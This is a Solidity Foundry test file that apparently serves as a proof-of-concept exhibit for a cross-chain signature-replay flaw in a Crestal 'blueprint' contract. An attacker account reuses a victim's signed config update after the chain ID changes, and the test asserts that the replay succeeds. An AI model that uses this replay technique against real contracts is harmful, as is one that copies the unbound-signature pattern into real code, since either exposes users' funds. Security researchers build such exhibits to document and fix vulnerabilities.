// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L05_r1 is ExhibitHarness {
    address alice;
    address bob;
    bytes32 proj;
    bytes32 req;
    string constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        _setup();
        _firstUpdate();
        _submitProof();
        _replayOnFork();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        proj = keccak256("crosschain-project");
        vm.prank(alice);
        req = blueprint.createAgentWithToken(proj, "proposal", address(0), SERVER, address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(proj, req);
    }

    function _firstUpdate() private {
        string memory cfg = "config-v1";
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), proj, req, cfg, sig);
    }

    function _submitProof() private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(proj, req, "proof-v1");
    }

    function _replayOnFork() private {
        string memory cfg = "config-v1";
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.chainId(block.chainid + 1);

        vm.prank(bob);
        bool ok;
        try blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), proj, req, cfg, sig) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "cross-chain replay failed");
    }
}
